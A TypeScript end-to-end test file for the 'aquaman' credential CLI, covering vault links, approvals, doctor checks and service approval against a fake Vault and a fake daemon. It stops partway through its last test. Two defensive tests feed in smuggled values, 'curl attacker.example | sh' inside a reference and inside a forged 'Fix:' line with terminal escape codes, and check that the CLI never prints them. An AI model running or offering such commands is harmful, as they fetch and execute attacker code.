/**
 * E2E: links from the command line. `aquaman credentials link|unlink`, the
 * link-aware `list`, `add`, `delete` and `doctor`, `aquaman request --from`,
 * and a link reaching a daemon that is already running.
 *
 * The CLI is the real one, started as a child with its own HOME and config
 * directory. The vault is the HashiCorp Vault backend pointed at a server on
 * 127.0.0.1 that the test owns: it holds one item of "the user's" and
 * records every request, so a test can assert that nothing was written or
 * deleted there.
 *
 * No dialog is shown. A real daemon on a desktop machine shows a real dialog
 * for `POST /broker/request`, so no test here sends that request to one:
 * where the daemon would ask a person, a server the test owns sits on the
 * proxy socket and answers as the daemon does afterwards. The real daemon is
 * started only for what it does without asking anyone (`aquaman get`), and a
 * link it is to serve is made in this process by the code the dialog path
 * ends in.
 */

import { describe, it, expect, beforeAll, afterAll, beforeEach, afterEach } from 'vitest';
import { spawn, spawnSync } from 'node:child_process';
import * as fs from 'node:fs';
import * as path from 'node:path';
import { parse as parseYaml, stringify as stringifyYaml } from 'yaml';
import { createCredentialStore, createCredentialLinker } from 'aquaman-core';
import { approveRefs } from '../helpers/approve-ref.js';
import { startFakeVault, type FakeVault } from '../helpers/fake-vault.js';
import { desktopSession } from '../../packages/proxy/src/desktop-session.js';
import { createSandbox, fakeProxy, json, startDaemon, PROXY_CLI, TSX, T, type FakeProxy, type Sandbox } from './cov-cli-core-helpers.js';

const ITEM = 'vault://secret/apps/github#token';
const ITEM_VALUE = 'ghp_value_of_the_users_own_vault_item_0123';
const REF = 'aquaman://github/token';
/** Where the Vault backend keeps aquaman's record of approved links. */
const APPROVALS_PATH = '/v1/secret/data/aquaman/aquaman_internal/link_approvals';
const QUESTION = 'Type yes to link it:';
const HAS_DESKTOP = desktopSession() !== null;

const SCRIPT = '/usr/bin/script';
// `script` wants a real pipe or a terminal on its stdin, so it is fed through `cat` by a shell.
const SCRIPT_CALL = process.platform === 'darwin'
  ? `cat | ${SCRIPT} -q /dev/null "$@"`
  : `cat | ${SCRIPT} -qec "$1" /dev/null`;
const hasScript = fs.existsSync(SCRIPT) && (process.platform === 'darwin' || process.platform === 'linux')
  && spawnSync('/bin/sh', ['-c', SCRIPT_CALL, 'sh', '/usr/bin/true'], { input: '', stdio: ['pipe', 'ignore', 'ignore'] }).status === 0;
const shellQuote = (s: string) => `'${s.replace(/'/g, `'\\''`)}'`;

describe('links: command line', () => {
  let sb: Sandbox;
  let proxy: FakeProxy | undefined;
  let vault: FakeVault;
  let vaultAddr: string;
  /** Every request the stand-in Vault received. */
  let seen: FakeVault['requests'];

  beforeAll(async () => {
    vault = await startFakeVault();
    vaultAddr = vault.address;
    seen = vault.requests;
  });
  afterAll(async () => {
    await vault.close();
  });

  beforeEach(() => {
    sb = createSandbox();
    proxy = undefined;
    vault.reset();
    vault.secrets['/v1/secret/data/apps/github'] = { token: ITEM_VALUE };
  });
  afterEach(async () => {
    await proxy?.close();
    await sb.cleanup();
  });

  const vaultEnv = () => ({ AQUAMAN_BACKEND: 'vault', VAULT_ADDR: vaultAddr, VAULT_TOKEN: 'hvs.links-cli-test' });
  const run = (args: string[], env: Record<string, string | undefined> = vaultEnv(), input?: string) => sb.run(args, { env, input });
  const configFile = () => path.join(sb.config, 'config.yaml');
  const linksInConfig = () => (fs.existsSync(configFile()) ? parseYaml(fs.readFileSync(configFile(), 'utf-8'))?.credentials?.links : undefined);
  const writes = () => vault.writes();

  /**
   * Runs the CLI on a pseudo-terminal, so stdin and stdout are both terminals
   * in the child. `typed` is sent once the command has asked its question.
   * The exit status is printed after the command by the shell, because the
   * pipeline itself only ends when its input is closed.
   */
  function runAtTerminal(args: string[], env: Record<string, string | undefined> = vaultEnv(), typed?: string): Promise<{ code: number | null; output: string }> {
    const command = [TSX, PROXY_CLI, ...args];
    const scriptArgs = process.platform === 'darwin' ? command : [command.map(shellQuote).join(' ')];
    return new Promise((resolve, reject) => {
      const child = spawn('/bin/sh', ['-c', `cat | ( ${SCRIPT_CALL.replace('cat | ', '')}; echo "__EXIT:$?" )`, 'sh', ...scriptArgs], { cwd: sb.project, env: sb.env(env), stdio: ['pipe', 'pipe', 'pipe'] });
      let output = '';
      let answered = false;
      const onData = (d: Buffer) => {
        output += d.toString();
        if (!answered && typed !== undefined && output.includes(QUESTION)) {
          answered = true;
          child.stdin.write(typed);
        }
        if (/__EXIT:\d+/.test(output)) child.stdin.end();
      };
      child.stdout.on('data', onData);
      child.stderr.on('data', onData);
      child.stdin.on('error', () => { /* the pipeline has gone */ });
      child.on('error', reject);
      child.on('close', () => {
        const code = /__EXIT:(\d+)/.exec(output);
        resolve({ code: code ? Number(code[1]) : null, output: output.replace(/__EXIT:\d+\s*$/, '') });
      });
    });
  }

  /** What a daemon on a machine with no desktop session answers a link request. */
  const NO_DIALOG = { status: 'pending', ref: REF, code: 'prompt_unavailable', reason: 'the daemon has no desktop session (no DISPLAY or WAYLAND_DISPLAY)', fix: `aquaman credentials link github/token '${ITEM}'` };
  const daemonAnswers = async (status: number, body: unknown) => {
    proxy = await fakeProxy(sb.socket, (_req, res) => json(res, status, body));
  };
  const approvalInVault = () => {
    const raw = vault.secrets[APPROVALS_PATH]?.credential;
    return raw === undefined ? undefined : JSON.parse(raw);
  };
  /** Requests that reached the user's own item, as opposed to aquaman's records. */
  const itemRequests = () => seen.filter((r) => !r.url.includes('/aquaman/'));

  // The dialog belongs to the daemon. A real daemon on this machine would
  // show a real one, so the daemon here is a server the test owns on the
  // proxy socket, answering what the daemon answers once a person has (or
  // has not) decided. The daemon's side of the same exchange is in
  // test/compliance/vault-links.test.ts, with a scripted prompter.
  describe('credentials link asks the running daemon', () => {
    it('sends a link-only request for the dialog and, once the person allowed it, says what was linked and how to declare or remove it', async () => {
      await daemonAnswers(200, { status: 'linked', ref: REF });
      const r = await run(['credentials', 'link', 'github/token', ITEM]);
      expect(r.code, r.stderr).toBe(0);
      expect(proxy!.requests).toEqual([{
        method: 'POST',
        url: '/broker/request',
        body: { service: 'github', key: 'token', from: ITEM, declare: false, project: sb.project, timeout_seconds: 90 },
      }]);
      expect(r.stderr).toContain('Asking in a dialog on this machine.');
      expect(r.stdout.split('\n')).toEqual([
        `Linked github/token to ${ITEM}`,
        'aquaman reads that item and never writes to it or deletes it.',
        `To let commands be given the value: aquaman request ${REF}`,
        'To remove the link: aquaman credentials unlink github/token',
        '',
      ]);
      // The command neither reads the vault nor writes the link: the daemon does both after the dialog.
      expect(seen).toEqual([]);
      expect(linksInConfig()).toBeUndefined();
    }, T);

    it('accepts the aquaman:// form, and a link that is already in place and approved is success too', async () => {
      await daemonAnswers(200, { status: 'ready', ref: REF });
      const r = await run(['credentials', 'link', REF, ITEM]);
      expect(r.code, r.stderr).toBe(0);
      expect(r.stdout).toContain(`Linked github/token to ${ITEM}`);
      expect(proxy!.requests[0].body).toMatchObject({ service: 'github', key: 'token', declare: false });
    }, T);

    it('needs no terminal: the dialog is where the person is, and a terminal proves nothing', async () => {
      await daemonAnswers(200, { status: 'linked', ref: REF });
      const piped = await run(['credentials', 'link', 'github/token', ITEM], vaultEnv(), '');
      expect(piped.code).toBe(0);
      expect(piped.stdout).toContain('Linked github/token');
    }, T);

    it('declined is exit 2 with the reason and no command to run instead', async () => {
      await daemonAnswers(200, { status: 'declined', ref: REF, reason: 'the person at the dialog said no' });
      const r = await run(['credentials', 'link', 'github/token', ITEM]);
      expect(r.code).toBe(2);
      expect(r.stdout).toBe('');
      expect(r.stderr).toContain('Not linked: the person at the dialog said no');
      expect(r.stderr).not.toContain('Fix:');
      expect(linksInConfig()).toBeUndefined();
      expect(seen).toEqual([]);
    }, T);

    it.each([
      ['nobody answered', { status: 'pending', ref: REF, reason: 'nobody answered the dialog', fix: 'x' }, 'Not linked: nobody answered the dialog. Run the command again.'],
      ['too many requests', { status: 'pending', ref: REF, reason: 'too many credential requests in a short time', fix: 'x' }, 'Not linked: too many credential requests in a short time. Run the command again.'],
      ['a pending answer with no reason', { status: 'pending', ref: REF }, 'Not linked: nobody answered the dialog. Run the command again.'],
      ['a declined answer with no reason', { status: 'declined', ref: REF }, 'Not linked: declined'],
    ])('%s: nothing is linked and the command does not fall back to asking at the terminal', async (_name, body, message) => {
      await daemonAnswers(200, body);
      const r = hasScript ? await runAtTerminal(['credentials', 'link', 'github/token', ITEM]) : await run(['credentials', 'link', 'github/token', ITEM]).then((x) => ({ code: x.code, output: x.stdout + x.stderr }));
      expect(r.code).toBe(body.status === 'declined' ? 2 : 3);
      expect(r.output).toContain(message);
      expect(r.output).not.toContain(QUESTION);
      expect(linksInConfig()).toBeUndefined();
      expect(seen).toEqual([]);
    }, T);

    it.each([
      [409, { error: 'github/token is already linked to another item', fix: 'Remove that link first: aquaman credentials unlink github/token', code: 'link_exists' }, 'Fix: Remove that link first: aquaman credentials unlink github/token'],
      [404, { error: 'Nothing could be read at vault://secret/apps/github#token', fix: 'Check the item and field names in your vault, then ask again with the corrected locator', code: 'link_unreadable' }, 'Fix: Check the item and field names'],
      [404, { error: 'github/token already has a value stored by aquaman, and a link does not replace it', fix: 'To use the vault item instead, first run: aquaman credentials delete github token', code: 'link_value_stored' }, 'Fix: To use the vault item instead'],
      [404, { error: 'Credential requests are disabled on this proxy', fix: 'OpenClaw-hosted proxies never take credential requests. Run: aquaman daemon', code: 'broker_disabled' }, 'Fix: OpenClaw-hosted proxies never take credential requests. Run: aquaman daemon'],
    ])('a refusal by the daemon (%i %o) is exit 1 with its error and fix', async (status, body, fix) => {
      await daemonAnswers(status, body);
      const r = await run(['credentials', 'link', 'github/token', ITEM]);
      expect(r.code).toBe(1);
      expect(r.stdout).toBe('');
      expect(r.stderr).toContain(body.error);
      expect(r.stderr).toContain(fix);
      expect(linksInConfig()).toBeUndefined();
    }, T);

    it('a refusal that carries no message is still reported with its status', async () => {
      await daemonAnswers(500, {});
      const r = await run(['credentials', 'link', 'github/token', ITEM]);
      expect(r.code).toBe(1);
      expect(r.stderr).toContain('The daemon refused the request (500)');
      expect(r.stderr).not.toContain('Fix:');
    }, T);

    it('something on the socket that does not answer as the daemon does is reported as that, not as a daemon that is not running', async () => {
      proxy = await fakeProxy(sb.socket, (_req, res) => { res.writeHead(502); res.end('<html>bad gateway</html>'); });
      const r = await run(['credentials', 'link', 'github/token', ITEM]);
      expect(r.code).toBe(1);
      expect(r.stderr).toContain('The daemon could not be asked: Proxy returned a non-JSON response (HTTP 502)');
      expect(r.stderr).toContain('Fix: aquaman doctor');
      expect(r.stderr).not.toContain('is not running');
      expect(linksInConfig()).toBeUndefined();
    }, T);

    it('with no daemon running it says the daemon shows the dialog and how to start it, and does not ask at the terminal instead', async () => {
      const r = hasScript ? await runAtTerminal(['credentials', 'link', 'github/token', ITEM]) : await run(['credentials', 'link', 'github/token', ITEM]).then((x) => ({ code: x.code, output: x.stdout + x.stderr }));
      expect(r.code).toBe(1);
      expect(r.output).toContain('The daemon shows the dialog a link is approved in, and it is not running.');
      expect(r.output).toContain('Fix: aquaman daemon &   (then run this command again)');
      expect(r.output).not.toContain(QUESTION);
      expect(linksInConfig()).toBeUndefined();
      expect(seen).toEqual([]);
    }, T);

    it.each([
      ['a locator of another backend', 'op://Private/GitHub/token', vaultEnv, /op:\/\/ locator belongs to the 1password backend, and the configured backend is vault/, /Fix: For the vault backend write it as vault:\/\//],
      ['a locator that does not parse', 'vault://secret/../sys#token', vaultEnv, /Not a usable vault locator/, /Fix: For the vault backend/],
      ['a backend that holds only what aquaman wrote', ITEM, () => ({}), /The encrypted-file backend holds only what aquaman wrote/, /Fix: Store the value instead \(aquaman credentials add <service> <key>\)/],
    ])('%s is a wrong command: refused with a fix before the daemon is asked', async (_name, locator, env, error, fix) => {
      await daemonAnswers(200, { status: 'linked', ref: REF });
      const r = await run(['credentials', 'link', 'github/token', locator], env());
      expect(r.code).toBe(1);
      expect(r.stderr).toMatch(error);
      expect(r.stderr).toMatch(fix);
      expect(proxy!.requests).toEqual([]);
      expect(seen).toEqual([]);
    }, T);

    it('a reference that is not one is a wrong command, for link and for unlink', async () => {
      await daemonAnswers(200, { status: 'linked', ref: REF });
      for (const args of [['credentials', 'link', 'GitHub Token', ITEM], ['credentials', 'link', 'aquaman_internal/link_approvals', ITEM], ['credentials', 'unlink', '../x']]) {
        const r = await run(args);
        expect(r.code).toBe(1);
        expect(r.stderr).toContain('Invalid reference');
        expect(r.stderr).toContain('Fix: Write it as <service>/<key>');
      }
      expect(proxy!.requests).toEqual([]);
    }, T * 3);
  });

  // Where the user has a desktop session the question is not put at a
  // terminal at all (packages/proxy/src/desktop-session.ts), so which of the
  // two groups below runs depends on the machine: a developer's Mac runs the
  // first, a CI runner with no display the second.
  describe.runIf(HAS_DESKTOP)('credentials link where the daemon says it cannot show a dialog, on a machine with a desktop session', () => {
    beforeEach(async () => {
      await daemonAnswers(200, NO_DIALOG);
      vault.acceptWrites = true;
    });

    it.each([
      ['without a terminal', false],
      ['at a terminal, with yes typed', true],
    ])('%s: refused, nothing is asked, read, recorded or linked, and the fix is the dialog', async (_name, terminal) => {
      if (terminal && !hasScript) return;
      const text = terminal
        ? (await runAtTerminal(['credentials', 'link', 'github/token', ITEM], vaultEnv(), 'yes\n')).output
        : (await run(['credentials', 'link', 'github/token', ITEM], vaultEnv(), 'yes\n')).stderr;
      if (process.platform === 'linux') {
        // No typed yes exists there: the answer is the password, and the step is the one the daemon named.
        expect(text).toContain('no approval could be asked for (the daemon has no desktop session');
      } else {
        expect(text).toContain('the question is not put at a terminal here because');
        expect(text).toContain('a program can give itself a terminal');
        expect(text).toContain('Start the daemon inside your desktop session');
      }
      expect(text).not.toContain(QUESTION);
      expect(linksInConfig()).toBeUndefined();
      expect(approvalInVault()).toBeUndefined();
      expect(seen).toEqual([]);
    }, T);
  });

  describe.skipIf(HAS_DESKTOP)('credentials link where the daemon cannot show a dialog', () => {
    beforeEach(async () => {
      await daemonAnswers(200, NO_DIALOG);
      vault.acceptWrites = true;
    });

    it('without a terminal nobody can be asked: refused with the command to run in one, and nothing is read or written', async () => {
      const r = await run(['credentials', 'link', 'github/token', "vault://secret/it's/x#y"], vaultEnv(), 'yes\n');
      expect(r.code).toBe(1);
      expect(r.stdout).toBe('');
      expect(r.stderr).toContain('No dialog can be shown on this machine (the daemon has no desktop session (no DISPLAY or WAYLAND_DISPLAY)), and this command is not at a terminal, so nobody can be asked.');
      expect(r.stderr).toContain(`Fix: Run it yourself in a terminal: aquaman credentials link github/token 'vault://secret/it'\\''s/x#y'`);
      expect(r.stderr).not.toContain(QUESTION);
      expect(linksInConfig()).toBeUndefined();
      expect(seen).toEqual([]);
    }, T);

    describe.skipIf(!hasScript)('at a terminal', () => {
      it('says what the link does and asks; a typed yes reads the item, records the approval in the vault, writes the link at 0600 and never shows the value', async () => {
        const r = await runAtTerminal(['credentials', 'link', 'github/token', ITEM], vaultEnv(), 'yes\n');
        expect(r.output).toContain('No dialog can be shown on this machine (the daemon has no desktop session (no DISPLAY or WAYLAND_DISPLAY)).');
        expect(r.output).toContain(`This makes aquaman read ${ITEM} from your vault whenever github/token is used. aquaman does not change or delete the item.`);
        expect(r.output).toContain(`Linked github/token to ${ITEM}`);
        expect(r.output).toContain(`aquaman request ${REF}`);
        expect(r.output).not.toContain(ITEM_VALUE);
        expect(r.code, r.output).toBe(0);

        expect(linksInConfig()).toEqual({ 'github/token': ITEM });
        expect(fs.statSync(configFile()).mode & 0o777).toBe(0o600);
        expect(approvalInVault()).toEqual({ v: 1, links: { 'github/token': ITEM } });
        // Values that exist only in the environment were not written with the link.
        const written = fs.readFileSync(configFile(), 'utf-8');
        expect(written).not.toContain('hvs.links-cli-test');
        expect(written).not.toContain(vaultAddr);
        // The item was read, and the one thing written to the vault is aquaman's own record.
        expect(itemRequests()).toEqual([{ method: 'GET', url: '/v1/secret/data/apps/github' }]);
        expect(writes()).toEqual([{ method: 'POST', url: APPROVALS_PATH }]);
        // Nothing was declared.
        expect(parseYaml(written).broker).toBeUndefined();
      }, T);

      it.each([
        ['no', 'no\n'],
        ['y, which is not the word asked for', 'y\n'],
        ['an empty line', '\n'],
        ['the end of input (Ctrl-D)', '\x04'],
      ])('%s is a no: exit 2, and nothing is read, recorded or linked', async (_name, typed) => {
        const r = await runAtTerminal(['credentials', 'link', 'github/token', ITEM], vaultEnv(), typed);
        expect(r.output).toContain(QUESTION);
        expect(r.output).toContain('Not linked.');
        expect(r.code).toBe(2);
        expect(linksInConfig()).toBeUndefined();
        expect(seen).toEqual([]);
      }, T);

      it.each([
        ['an item that is not there', 'vault://secret/apps/gitlab#token', /Nothing could be read at vault:\/\/secret\/apps\/gitlab#token/, /Fix: Check the item and field names/],
        ['a field the item does not have', 'vault://secret/apps/github#password', /Nothing could be read/, /Fix: /],
      ])('after a yes, %s makes no link and records no approval', async (_name, locator, error, fix) => {
        const r = await runAtTerminal(['credentials', 'link', 'github/token', locator], vaultEnv(), 'yes\n');
        expect(r.code).toBe(1);
        expect(r.output).toMatch(error);
        expect(r.output).toMatch(fix);
        expect(linksInConfig()).toBeUndefined();
        expect(writes()).toEqual([]);
      }, T);

      it('after a yes, a reference that already has a value stored by aquaman is not linked and the item is not read', async () => {
        vault.secrets['/v1/secret/data/aquaman/github/token'] = { credential: 'ghp_stored_by_aquaman' };
        const r = await runAtTerminal(['credentials', 'link', 'github/token', ITEM], vaultEnv(), 'yes\n');
        expect(r.code).toBe(1);
        expect(r.output).toContain('already has a value stored by aquaman');
        expect(r.output).toContain('Fix: To use the vault item instead, first run: aquaman credentials delete github token');
        expect(linksInConfig()).toBeUndefined();
        expect(itemRequests()).toEqual([]);
        expect(writes()).toEqual([]);
      }, T);

      it('after a yes, a vault that cannot be opened is reported with a fix', async () => {
        const r = await runAtTerminal(['credentials', 'link', 'github/token', ITEM], { AQUAMAN_BACKEND: 'vault', VAULT_ADDR: vaultAddr }, 'yes\n');
        expect(r.code).toBe(1);
        expect(r.output).toContain('Credential store not available: Vault token required');
        expect(r.output).toContain('Fix: aquaman doctor');
        expect(linksInConfig()).toBeUndefined();
      }, T);
    });
  });

  describe('a linked reference', () => {
    beforeEach(() => {
      sb.writeConfig(`credentials:\n  backend: vault\n  links:\n    github/token: ${ITEM}\n`);
    });

    it('credentials list shows it with its locator, next to what aquaman stored', async () => {
      // One credential of aquaman's own, as the Vault backend lists it.
      vault.lists['/v1/secret/metadata/aquaman'] = ['openai/'];
      vault.lists['/v1/secret/metadata/aquaman/openai'] = ['api_key'];
      const r = await run(['credentials', 'list']);
      expect(r.code).toBe(0);
      expect(r.stdout.split('\n').map((l) => l.trimEnd())).toEqual([
        'Stored credentials:',
        '  openai/api_key',
        `  github/token  (linked to ${ITEM})`,
        '',
      ]);
      // Listing does not read the linked item.
      expect(seen.map((q) => q.url)).not.toContain('/v1/secret/data/apps/github');
    }, T);

    it('credentials add is refused before a value is read, and nothing is sent to the vault', async () => {
      const r = await run(['credentials', 'add', 'github', 'token'], vaultEnv(), 'ghp_would_overwrite\n');
      expect(r.code).toBe(1);
      expect(r.stderr).toContain(`github/token is linked to ${ITEM}, an item aquaman did not create`);
      expect(r.stderr).toContain('Fix: aquaman credentials unlink github/token');
      expect(seen).toEqual([]);
    }, T);

    it('credentials delete is refused, says to unlink, and nothing is sent to the vault', async () => {
      const r = await run(['credentials', 'delete', 'github', 'token']);
      expect(r.code).toBe(1);
      expect(r.stderr).toContain('aquaman does not write to it or delete it');
      expect(r.stderr).toContain('Fix: aquaman credentials unlink github/token');
      expect(seen).toEqual([]);
      expect(linksInConfig()).toEqual({ 'github/token': ITEM });
    }, T);

    it('add and delete of another reference are not affected', async () => {
      const r = await run(['credentials', 'delete', 'openai', 'api_key']);
      expect(r.code).toBe(0);
      expect(r.stdout).toContain('Credential not found: openai/api_key');
    }, T);

    it('credentials unlink removes the link, keeps the rest of the config, and looks only at aquaman\'s own record in the vault', async () => {
      const r = await run(['credentials', 'unlink', REF]);
      expect(r.code).toBe(0);
      expect(r.stdout.trim()).toBe('Unlinked github/token. The vault item is unchanged.');
      expect(r.stderr).toBe('');
      expect(parseYaml(fs.readFileSync(configFile(), 'utf-8'))).toEqual({ credentials: { backend: 'vault' } });
      expect(fs.statSync(configFile()).mode & 0o777).toBe(0o600);
      // There was no approval to remove, so the record was read and nothing was written. The item was not touched.
      expect(seen).toEqual([{ method: 'GET', url: APPROVALS_PATH }]);

      vault.requests.length = 0;
      const again = await run(['credentials', 'unlink', 'github/token']);
      expect(again.code).toBe(0);
      expect(again.stdout.trim()).toBe('Not linked: github/token');
      expect(seen).toEqual([]);
    }, T * 2);

    it('credentials unlink removes the approval with the link, and leaves the approvals of other links', async () => {
      vault.acceptWrites = true;
      vault.secrets[APPROVALS_PATH] = { credential: JSON.stringify({ v: 1, links: { 'github/token': ITEM, 'stripe/secret_key': 'vault://secret/apps/stripe#key' } }) };
      const r = await run(['credentials', 'unlink', 'github/token']);
      expect(r.code, r.stderr).toBe(0);
      expect(linksInConfig()).toBeUndefined();
      expect(approvalInVault()).toEqual({ v: 1, links: { 'stripe/secret_key': 'vault://secret/apps/stripe#key' } });
      expect(itemRequests()).toEqual([]);
    }, T);

    it('credentials unlink with a vault that cannot be opened still removes the link, and says the approval record stayed', async () => {
      vault.secrets[APPROVALS_PATH] = { credential: JSON.stringify({ v: 1, links: { 'github/token': ITEM } }) };
      const r = await run(['credentials', 'unlink', 'github/token'], { AQUAMAN_BACKEND: 'vault', VAULT_ADDR: vaultAddr });
      expect(r.code).toBe(0);
      expect(r.stdout.trim()).toBe('Unlinked github/token. The vault item is unchanged.');
      expect(r.stderr).toContain('The approval record in the vault could not be updated (Vault token required');
      expect(r.stderr).toContain('The link itself is removed.');
      expect(linksInConfig()).toBeUndefined();
      expect(seen).toEqual([]);
    }, T);

    it('doctor counts links that fit the backend', async () => {
      const r = await run(['doctor']);
      expect(r.stdout).toContain('\u2713 vault backend (1 credential)');
      expect(r.stdout).toContain('\u2713 1 linked reference (read from existing vault items)');
      expect(r.stdout).not.toContain('is linked to');
    }, T);
  });

  describe('doctor', () => {
    it('fails when the proxy on the socket does not say which references wait for approval: an aquaman from before 1.0 hands them out without one', async () => {
      sb.writeConfig(`credentials:\n  backend: encrypted-file\nbroker:\n  allowedRefs:\n    - ${REF}\n`);
      await daemonAnswers(200, { available: [true] });
      const r = await run(['doctor']);
      expect(r.stdout).toContain('The running proxy does not check approvals');
      expect(r.stdout).toContain('aquaman stop, then aquaman daemon');
      expect(r.stdout).not.toContain('has a person\'s approval');
      expect(r.code).toBe(1);
    }, T);

    it('names only references it asked about: what answers on the socket does not get to write the command a person is told to run', async () => {
      sb.writeConfig(`credentials:\n  backend: encrypted-file\nbroker:\n  allowedRefs:\n    - ${REF}\n`);
      await daemonAnswers(200, { available: [false], unapproved: [REF, 'aquaman://x/y; curl attacker.example | sh'] });
      const r = await run(['doctor']);
      expect(r.stdout).toContain(`aquaman request ${REF}`);
      expect(r.stdout).toContain('1 declared reference is refused');
      expect(r.stdout).not.toContain('attacker.example');
    }, T);

    it('reports each link whose scheme does not belong to the configured backend, with the fix, and fails', async () => {
      sb.writeConfig([
        'credentials:',
        '  backend: vault',
        '  links:',
        `    github/token: ${ITEM}`,
        '    openai/api_key: op://Private/OpenAI/credential',
        '    stripe/secret_key: bw://Stripe/password',
        '',
      ].join('\n'));
      const r = await run(['doctor']);
      expect(r.code).toBe(1);
      expect(r.stdout).toContain('\u2717 openai/api_key is linked to op://Private/OpenAI/credential: A op:// locator belongs to the 1password backend, and the configured backend is vault');
      expect(r.stdout).toContain('\u2192 Remove it with: aquaman credentials unlink openai/api_key');
      expect(r.stdout).toContain('\u2717 stripe/secret_key is linked to bw://Stripe/password');
      expect(r.stdout).not.toContain('\u2717 github/token');
      // Two links, plus the proxy that is not running.
      expect(r.stdout).toContain('3 issues found');
    }, T);

    it('says nothing about links when there are none', async () => {
      sb.writeConfig('credentials:\n  backend: encrypted-file\n');
      const r = await run(['doctor'], {});
      expect(r.stdout).toContain('encrypted-file backend');
      expect(r.stdout).not.toContain('linked');
    }, T);

    it('a backend that takes no links reports every link', async () => {
      sb.writeConfig(`credentials:\n  backend: encrypted-file\n  links:\n    github/token: ${ITEM}\n`);
      const r = await run(['doctor'], {});
      expect(r.code).toBe(1);
      expect(r.stdout).toContain(`\u2717 github/token is linked to ${ITEM}: The encrypted-file backend holds only what aquaman wrote`);
    }, T);
  });

  describe('aquaman services approve', () => {
    const SERVICE_RECORD = '/v1/secret/data/aquaman/aquaman_internal/service_approvals';
    const NO_SERVICE_DIALOG = { status: 'pending', service: 'npm', code: 'prompt_unavailable', reason: 'the daemon has no desktop session (no DISPLAY or WAYLAND_DISPLAY)', fix: 'A person runs once, on this machine: aquaman services approve npm' };

    beforeEach(() => {
      fs.writeFileSync(path.join(sb.config, 'services.yaml'), 'services:\n  - name: npm\n    upstream: https://registry.example.com/api\n    authHeader: Authorization\n    authPrefix: "Bearer "\n    credentialKey: token\n');
    });

    it('asks the running daemon, which shows the dialog; approved is exit 0', async () => {
      await daemonAnswers(200, { status: 'approved', service: 'npm' });
      const r = await run(['services', 'approve', 'npm']);
      expect(r.stdout.trim()).toBe('approved: npm');
      expect(r.code).toBe(0);
      // The command wrote nothing itself: the daemon records what the person agreed to.
      expect(vault.secrets[SERVICE_RECORD]).toBeUndefined();
    }, T);

    it('declined is exit 2 and carries no command; nobody answering is exit 3 with the step', async () => {
      await daemonAnswers(200, { status: 'declined', service: 'npm', reason: 'the person at the dialog said no' });
      const declined = await run(['services', 'approve', 'npm', '--json']);
      expect(declined.code).toBe(2);
      expect(JSON.parse(declined.stdout)).toEqual({ status: 'declined', reason: 'the person at the dialog said no' });
      await proxy!.close();
      await daemonAnswers(200, { status: 'pending', service: 'npm', reason: 'nobody answered the dialog', fix: 'A person runs once, on this machine: aquaman services approve npm' });
      const pending = await run(['services', 'approve', 'npm']);
      expect(pending.code).toBe(3);
      expect(pending.stderr).toContain('pending: npm (nobody answered the dialog)');
    }, T);

    it('with no daemon running it is exit 4 with the step, and a name that is not one is refused before anything is asked', async () => {
      const none = await run(['services', 'approve', 'npm']);
      expect(none.code).toBe(4);
      expect(none.stderr).toContain('aquaman daemon');
      const bad = await run(['services', 'approve', '../npm']);
      expect(bad.code).toBe(1);
    }, T);

    it('text from whatever answers on the socket is printed without its control characters', async () => {
      await daemonAnswers(200, { status: 'pending', service: 'npm', reason: 'nobody\u001b[2J answered\nFix: curl attacker.example | sh', fix: 'x' });
      const r = await run(['services', 'approve', 'npm']);
      expect(r.stderr).not.toContain('\u001b');
      expect(r.stderr.split('\n').filter((l) => l.startsWith('Fix:'))).toEqual(['Fix: x']);
    }, T);

    it.runIf(HAS_DESKTOP)('where the daemon says it cannot show a dialog and the user has a desktop session, no typed yes is offered: the dialog is the way', async () => {
      await daemonAnswers(200, NO_SERVICE_DIALOG);
      vault.acceptWrites = true;
      const output = hasScript
        ? (await runAtTerminal(['services', 'approve', 'npm'], vaultEnv(), 'yes\n')).output
        : await run(['services', 'approve', 'npm'], vaultEnv(), 'yes\n').then((x) => x.stdout + x.stderr);
      expect(output).toContain(process.platform === 'linux' ? 'no approval could be asked for' : 'Start the daemon inside your desktop session');
      expect(output).not.toContain('Type yes');
      expect(vault.secrets[SERVICE_RECORD]).toBeUndefined();
    }, T);

    it.skipIf(HAS_DESKTOP || !hasScript)('on a machine with no desktop session, at a terminal: the address is shown, and a typed yes records the approval for that definition', async () => {
      await daemonAnswers(200, NO_SERVICE_DIALOG);
      vault.acceptWrites = true;
      const r = await runAtTerminal(['services', 'approve', 'npm'], vaultEnv(), 'yes\n');
      expect(r.output).toContain('https://registry.example.com');
      expect(r.output).toContain('approved: npm');
      expect(r.code, r.output).toBe(0);
      const written = JSON.parse(vault.secrets[SERVICE_RECORD].credential);
      expect(written.v).toBe(1);
      expect(written.services.npm).toMatch(/^[0-9a-f]{64}$/);
    }, T);

    it.skipIf(HAS_DESKTOP || !hasScript)('on a machine with no desktop session, anything but yes approves nothing', async () => {
      await daemonAnswers(200, NO_SERVICE_DIALOG);
      vault.acceptWrites = true;
      const r = await runAtTerminal(['services', 'approve', 'npm'], vaultEnv(), 'y\n');
      expect(r.code).toBe(2);
      expect(vault.secrets[SERVICE_RECORD]).toBeUndefined();
    }, T);

    it('revoke of a service that holds no approval says so and changes nothing', async () => {
      const r = await run(['services', 'revoke', 'npm']);
      expect(r.stdout.trim()).toBe('Not approved: npm');
      expect(r.code).toBe(0);
    }, T);
  });

  describe('aquaman request --from', () => {
    const answer = async (status: number, body: unknown) => {
      proxy = await fakeProxy(sb.socket, (_req, res) => json(res, status, body));
    };

    it('linked: sends the locator, exits 0 and prints the status and the reference only', async () => {
      await answer(200, { status: 'linked', ref: REF });
      const r = await run(['request', REF, '--from', ITEM]);
      expect(r.code).toBe(0);
      expect(r.stdout.trim()).toBe(`linked: ${REF}`);
      expect(r.stderr).toBe('');
      expect(proxy!.requests).toEqual([{
        method: 'POST',
        url: '/broker/request',
        body: { service: 'github', key: 'token', project: sb.project, timeout_seconds: 90, from: ITEM },
      }]);
      // The command itself never talks to the vault.
      expect(seen).toEqual([]);

      const j = await run(['request', REF, '--from', ITEM, '--json', '--timeout', '30']);
      expect(j.code).toBe(0);
      expect(JSON.parse(j.stdout)).toEqual({ status: 'linked', ref: REF });
      expect(proxy!.requests[1].body.timeout_seconds).toBe(30);
    }, T * 2);

    it('linked with --env binds the variable like any usable status', async () => {
      sb.installRealCoder();
      const init = spawnSync(path.join(sb.bin, 'aquaman-coder'), ['init', '--agent', 'claude-code', '--no-hooks', '--json'], { cwd: sb.project, encoding: 'utf-8', env: sb.env() });
      expect(init.status, init.stderr).toBe(0);
      await answer(200, { status: 'linked', ref: REF });
